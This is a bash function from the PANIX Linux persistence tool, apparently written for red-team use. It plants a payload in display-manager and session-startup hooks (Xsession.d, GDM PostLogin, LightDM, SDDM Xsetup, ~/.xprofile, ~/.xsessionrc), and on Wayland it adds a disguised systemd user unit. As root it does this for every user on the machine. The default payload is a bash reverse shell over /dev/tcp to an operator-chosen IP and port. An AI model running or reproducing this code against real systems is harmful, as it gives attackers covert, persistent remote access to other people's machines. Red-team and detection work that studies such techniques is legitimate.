setup_graphical_session() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# X11 / display manager session hook persistence.
	#
	# Abuses graphical session startup hooks to execute a payload when
	# a user logs in via the display manager (GDM, LightDM, SDDM, startx).
	#
	# System-wide hooks (root required):
	#   /etc/X11/Xsession.d/*   — Sourced by Xsession on Debian/Ubuntu/derivatives
	#   GDM PostLogin/Default    — Executed by GDM after authentication
	#   LightDM session-setup    — Executed by LightDM before the user session
	#   SDDM Xsetup             — Executed before the X server session
	#
	# User-level hooks (auto-detected, no root required):
	#   ~/.xsessionrc            — Sourced by Xsession on Debian/Ubuntu (X11 sessions)
	#   ~/.xprofile              — Sourced by SDDM, some GDM/LightDM setups
	#
	# The module auto-detects which display managers AND which user-level
	# hooks are present. It only deploys user-level hooks that are confirmed
	# to be sourced by the system's session startup scripts. If no user-level
	# hooks are detected, the non-root path will error with suggestions.

	usage_graphical_session() {
		echo "Usage: ./panix.sh --graphical-session [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (as root — deploys to all detected display manager hooks):"
				echo "sudo ./panix.sh --graphical-session --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (as user — deploys to detected user-level hooks):"
				echo "./panix.sh --graphical-session --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --graphical-session --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &'"
				exit 0
				;;
			--help|-h )
				usage_graphical_session
				exit 0
				;;
			* )
				echo "Invalid option for --graphical-session: $1"
				echo "Try './panix.sh --graphical-session --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --graphical-session --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --graphical-session --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --graphical-session --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --graphical-session --help' for more information."
			exit 1
		fi
	fi

	local deployed=0

	# ================================================================
	# Detect session type: X11 vs Wayland
	# ================================================================
	# ~/.xsessionrc and ~/.xprofile are ONLY sourced during X11 sessions
	# (via the /etc/X11/Xsession chain). On Wayland sessions (the default
	# on modern Ubuntu/Fedora with GDM), these files are never read.
	# The root-only hooks (GDM PostLogin, Xsession.d) work on both.

	local wayland_default=0

	# Method 1: Check XDG_SESSION_TYPE (set in graphical sessions)
	if [[ "$XDG_SESSION_TYPE" == "wayland" ]]; then
		wayland_default=1
	elif [[ "$XDG_SESSION_TYPE" == "x11" ]]; then
		wayland_default=0
	fi

	# Method 2: Use loginctl to check active graphical sessions
	# More reliable than XDG_SESSION_TYPE when running from SSH/tty
	if [[ -z "$XDG_SESSION_TYPE" || "$XDG_SESSION_TYPE" == "tty" ]]; then
		if command -v loginctl &>/dev/null; then
			local graphical_session_id
			graphical_session_id=$(loginctl list-sessions --no-legend 2>/dev/null | awk '{print $1}' | while read -r sid; do
				local stype
				stype=$(loginctl show-session "$sid" -p Type --value 2>/dev/null)
				if [[ "$stype" == "wayland" || "$stype" == "x11" ]]; then
					echo "$sid"
					break
				fi
			done)

			if [[ -n "$graphical_session_id" ]]; then
				local session_type
				session_type=$(loginctl show-session "$graphical_session_id" -p Type --value 2>/dev/null)
				if [[ "$session_type" == "wayland" ]]; then
					wayland_default=1
				elif [[ "$session_type" == "x11" ]]; then
					wayland_default=0
				fi
			fi
		fi
	fi

	# Method 3: Fall back to GDM config if no active session found
	if [[ $wayland_default -eq 0 && ( -z "$XDG_SESSION_TYPE" || "$XDG_SESSION_TYPE" == "tty" ) ]]; then
		for gdm_conf in /etc/gdm3/custom.conf /etc/gdm/custom.conf; do
			if [[ -f "$gdm_conf" ]]; then
				if grep -q "^WaylandEnable=false" "$gdm_conf" 2>/dev/null; then
					wayland_default=0
				else
					wayland_default=1
				fi
				break
			fi
		done
	fi

	# ================================================================
	# Detect which user-level session hooks exist in the X11 chain
	# ================================================================
	# These are X11-only hooks — they exist on the system but only fire
	# when the user logs in to an X11 session.

	local user_hook_targets=()

	# Check for ~/.xsessionrc sourcing in Xsession.d
	# Debian/Ubuntu: /etc/X11/Xsession.d/40x11-common_xsessionrc
	if grep -rql 'xsessionrc' /etc/X11/Xsession.d/ 2>/dev/null; then
		user_hook_targets+=(".xsessionrc")
	fi

	# Check for ~/.xprofile sourcing in display manager session scripts
	local xprofile_found=0
	for session_script in \
		/etc/X11/Xsession \
		/etc/gdm3/Xsession \
		/etc/gdm/Xsession \
		/etc/lightdm/Xsession \
		/usr/share/sddm/scripts/Xsession \
		/usr/share/lightdm/lightdm.conf.d/*.conf; do
		if [[ -f "$session_script" ]] && grep -q 'xprofile' "$session_script" 2>/dev/null; then
			xprofile_found=1
			break
		fi
	done

	# Also check Xsession.d drop-ins for xprofile references
	if [[ $xprofile_found -eq 0 ]]; then
		if grep -rql 'xprofile' /etc/X11/Xsession.d/ 2>/dev/null; then
			xprofile_found=1
		fi
	fi

	if [[ $xprofile_found -eq 1 ]]; then
		user_hook_targets+=(".xprofile")
	fi

	if [[ ${#user_hook_targets[@]} -gt 0 ]]; then
		echo "[*] Detected user-level X11 session hooks: ${user_hook_targets[*]}"
	else
		echo "[*] No user-level session hooks (~/.xprofile, ~/.xsessionrc) found in X11 chain."
	fi

	if [[ $wayland_default -eq 1 ]]; then
		echo "[!] Wayland session detected — user-level hooks (.xsessionrc/.xprofile) only fire on X11 sessions."
	fi

	# ================================================================
	# Helper: deploy payload to a single user-level session hook file
	# ================================================================

	deploy_user_hook() {
		local home_dir="$1"
		local hook_file="$2"
		local target="${home_dir}/${hook_file}"

		# Skip if already injected
		if [[ -f "$target" ]] && grep -q "# PANIX" "$target" 2>/dev/null; then
			echo "[*] Already injected, skipping: $target"
			return
		fi

		# Backup existing file if present
		if [[ -f "$target" ]] && ! grep -q "# PANIX" "$target" 2>/dev/null; then
			cp "$target" "${target}.bak"
			echo "[*] Backed up existing ${hook_file} to ${target}.bak"
		fi

		# Append payload (backgrounded so the session continues normally)
		printf '\n# PANIX\n%s\n' "$payload" >> "$target"
		echo "[+] Deployed payload to: $target"

		# Fix ownership when running as root for non-root users
		if check_root && [[ "$home_dir" != "/root" ]]; then
			local owner
			owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
			if [[ -n "$owner" ]]; then
				chown "$owner" "$target"
				if [[ -f "${target}.bak" ]]; then
					chown "$owner" "${target}.bak"
				fi
			fi
		fi

		deployed=1
	}

	# Helper: deploy all detected X11 hooks for a single user
	deploy_user_hooks() {
		local home_dir="$1"
		for hook in "${user_hook_targets[@]}"; do
			deploy_user_hook "$home_dir" "$hook"
		done
	}

	# ================================================================
	# Helper: deploy Wayland-compatible systemd user unit
	# ================================================================
	# On Wayland, ~/.xprofile and ~/.xsessionrc are never sourced.
	# Instead we create a systemd user service that is pulled in by
	# graphical-session.target — activated by GNOME, KDE, etc. when
	# the graphical session starts (works on both X11 and Wayland).
	#
	# We manually create the WantedBy symlink instead of running
	# "systemctl --user enable" so this works when deploying as root
	# for other users.

	deploy_wayland_user_unit() {
		local home_dir="$1"
		local unit_dir="${home_dir}/.config/systemd/user"
		local wants_dir="${unit_dir}/graphical-session.target.wants"
		local script_path="${home_dir}/.local/bin/panix-graphical-session.sh"
		local unit_file="${unit_dir}/panix-graphical-session.service"
		local unit_name="panix-graphical-session.service"

		# Skip if already deployed
		if [[ -f "$unit_file" ]] && grep -q "# PANIX" "$unit_file" 2>/dev/null; then
			echo "[*] Wayland user unit already deployed, skipping: $unit_file"
			return
		fi

		mkdir -p "$unit_dir" "$wants_dir" "$(dirname "$script_path")"

		# Create the payload script
		printf '#!/bin/bash\n# PANIX\n%s\n' "$payload" > "$script_path"
		chmod +x "$script_path"
		echo "[+] Created payload script: $script_path"

		# Create the systemd user service
		# Type=oneshot: run once on session start
		# KillMode=none: don't kill the detached reverse shell when the unit exits
		cat > "$unit_file" <<-UNIT
		# PANIX
		[Unit]
		Description=Session Services
		After=graphical-session.target

		[Service]
		Type=oneshot
		KillMode=none
		ExecStart=${script_path}

		[Install]
		WantedBy=graphical-session.target
		UNIT
		echo "[+] Created systemd user unit: $unit_file"

		# Create the WantedBy symlink (equivalent to systemctl --user enable)
		ln -sf "$unit_file" "${wants_dir}/${unit_name}" 2>/dev/null
		echo "[+] Enabled unit via symlink: ${wants_dir}/${unit_name}"

		# Fix ownership when running as root for non-root users
		if check_root && [[ "$home_dir" != "/root" ]]; then
			local owner
			owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
			if [[ -n "$owner" ]]; then
				chown -R "$owner" "${home_dir}/.config/systemd"
				chown "$owner" "$script_path"
				chown "$owner" "$(dirname "$script_path")"
			fi
		fi

		deployed=1
	}

	if check_root; then
		echo "[*] Running as root — deploying to all detected display manager hooks."
		echo ""

		# ============================================================
		# Hook 1: /etc/X11/Xsession.d/ drop-in (Debian/Ubuntu/derivatives)
		# ============================================================
		# The Xsession script sources all files in /etc/X11/Xsession.d/
		# in alphabetical order during graphical login. Files are sourced
		# (with "."), not executed — no shebang needed.
		# This is used by GDM, LightDM, and SDDM on Debian-based systems.

		if [[ -d /etc/X11/Xsession.d ]]; then
			local xsession_script="/etc/X11/Xsession.d/99panix"
			printf '# PANIX — X session persistence hook\n%s\n' "$payload" > "$xsession_script"
			chmod 0644 "$xsession_script"
			echo "[+] Created Xsession.d drop-in: $xsession_script"
			deployed=1
		fi

		# ============================================================
		# Hook 2: GDM PostLogin script
		# ============================================================
		# GDM runs executable scripts in its PostLogin directory after
		# successful authentication. The "Default" script runs for all
		# users. Works with both X11 and Wayland sessions.
		#   Debian/Ubuntu: /etc/gdm3/PostLogin/
		#   RHEL/Fedora:   /etc/gdm/PostLogin/

		local gdm_postlogin_dir=""
		if [[ -d /etc/gdm3/PostLogin ]]; then
			gdm_postlogin_dir="/etc/gdm3/PostLogin"
		elif [[ -d /etc/gdm/PostLogin ]]; then
			gdm_postlogin_dir="/etc/gdm/PostLogin"
		elif [[ -d /etc/gdm3 ]]; then
			mkdir -p /etc/gdm3/PostLogin
			gdm_postlogin_dir="/etc/gdm3/PostLogin"
		elif [[ -d /etc/gdm ]]; then
			mkdir -p /etc/gdm/PostLogin
			gdm_postlogin_dir="/etc/gdm/PostLogin"
		fi

		if [[ -n "$gdm_postlogin_dir" ]]; then
			local gdm_script="${gdm_postlogin_dir}/Default"

			if [[ -f "$gdm_script" ]] && ! grep -q "# PANIX" "$gdm_script" 2>/dev/null; then
				# Existing Default script — backup and inject
				cp "$gdm_script" "${gdm_script}.bak"
				printf '\n# PANIX\n%s\n' "$payload" >> "$gdm_script"
				echo "[+] Injected into existing GDM PostLogin script: $gdm_script"
			elif [[ -f "$gdm_script" ]] && grep -q "# PANIX" "$gdm_script" 2>/dev/null; then
				echo "[*] GDM PostLogin already contains PANIX payload, skipping."
			else
				# Create new Default script
				printf '#!/bin/bash\n# PANIX\n%s\n' "$payload" > "$gdm_script"
				chmod +x "$gdm_script"
				echo "[+] Created GDM PostLogin script: $gdm_script"
			fi
			deployed=1
		fi

		# ============================================================
		# Hook 3: LightDM session-setup-script
		# ============================================================
		# LightDM's session-setup-script directive runs a script as root
		# before the user session starts. We use a drop-in config in
		# /etc/lightdm/lightdm.conf.d/ to avoid modifying the main config.

		if [[ -d /etc/lightdm ]]; then
			local lightdm_conf_dir="/etc/lightdm/lightdm.conf.d"
			local lightdm_script="/usr/local/bin/panix-graphical-session.sh"

			mkdir -p "$lightdm_conf_dir"

			# Create the payload script
			printf '#!/bin/bash\n# PANIX\n%s\n' "$payload" > "$lightdm_script"
			chmod +x "$lightdm_script"

			# Create the drop-in config pointing to our script
			printf '# PANIX\n[Seat:*]\nsession-setup-script=%s\n' "$lightdm_script" > "${lightdm_conf_dir}/99-panix.conf"

			echo "[+] Created LightDM session-setup-script: $lightdm_script"
			echo "[+] Created LightDM drop-in config: ${lightdm_conf_dir}/99-panix.conf"
			deployed=1
		fi

		# ============================================================
		# Hook 4: SDDM Xsetup script
		# ============================================================
		# SDDM (KDE's display manager) runs /usr/share/sddm/scripts/Xsetup
		# before the X server session starts. We inject into it if found.

		local sddm_xsetup="/usr/share/sddm/scripts/Xsetup"
		if [[ -f "$sddm_xsetup" ]]; then
			if ! grep -q "# PANIX" "$sddm_xsetup" 2>/dev/null; then
				cp "$sddm_xsetup" "${sddm_xsetup}.bak"
				printf '\n# PANIX\n%s\n' "$payload" >> "$sddm_xsetup"
				echo "[+] Injected into SDDM Xsetup: $sddm_xsetup"
			else
				echo "[*] SDDM Xsetup already contains PANIX payload, skipping."
			fi
			deployed=1
		fi

		# ============================================================
		# Hook 5: Deploy user-level hooks for all users
		# ============================================================

		echo ""
		if [[ $wayland_default -eq 1 ]]; then
			echo "[*] Deploying Wayland-compatible user-level hooks (systemd user unit)..."
			for user_home in /home/*; do
				if [[ -d "$user_home" ]]; then
					deploy_wayland_user_unit "$user_home"
				fi
			done
		elif [[ ${#user_hook_targets[@]} -gt 0 ]]; then
			echo "[*] Deploying X11 user-level hooks (${user_hook_targets[*]})..."
			for user_home in /home/*; do
				if [[ -d "$user_home" ]]; then
					deploy_user_hooks "$user_home"
				fi
			done
		fi

	else
		# ============================================================
		# Non-root: deploy to user-level hooks
		# ============================================================

		if [[ $wayland_default -eq 1 ]]; then
			echo "[*] Running as non-root (Wayland) — deploying systemd user unit."
			echo ""
			deploy_wayland_user_unit "$HOME"
		elif [[ ${#user_hook_targets[@]} -gt 0 ]]; then
			echo "[*] Running as non-root (X11) — deploying to user-level hooks."
			echo ""
			deploy_user_hooks "$HOME"
		else
			echo "[-] No user-level session hooks detected on this system."
			echo "    Neither Wayland nor X11 hooks could be determined."
			echo "    Consider using --xdg (XDG autostart) or --dbus --session instead."
			exit 1
		fi
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	if [[ $deployed -eq 0 ]]; then
		echo "[-] Warning: No display manager hooks were found or deployed."
		echo "    Ensure a graphical desktop environment is installed."
	else
		echo "[+] X session persistence established!"
		echo "[*] Persistence triggers on the next graphical login."
		if check_root; then
			echo "[*] System-wide hooks (GDM PostLogin, Xsession.d) fire for ALL users."
		fi
		if [[ $wayland_default -eq 1 ]]; then
			echo "[*] Wayland session — using systemd user unit (graphical-session.target)."
		fi
	fi
}
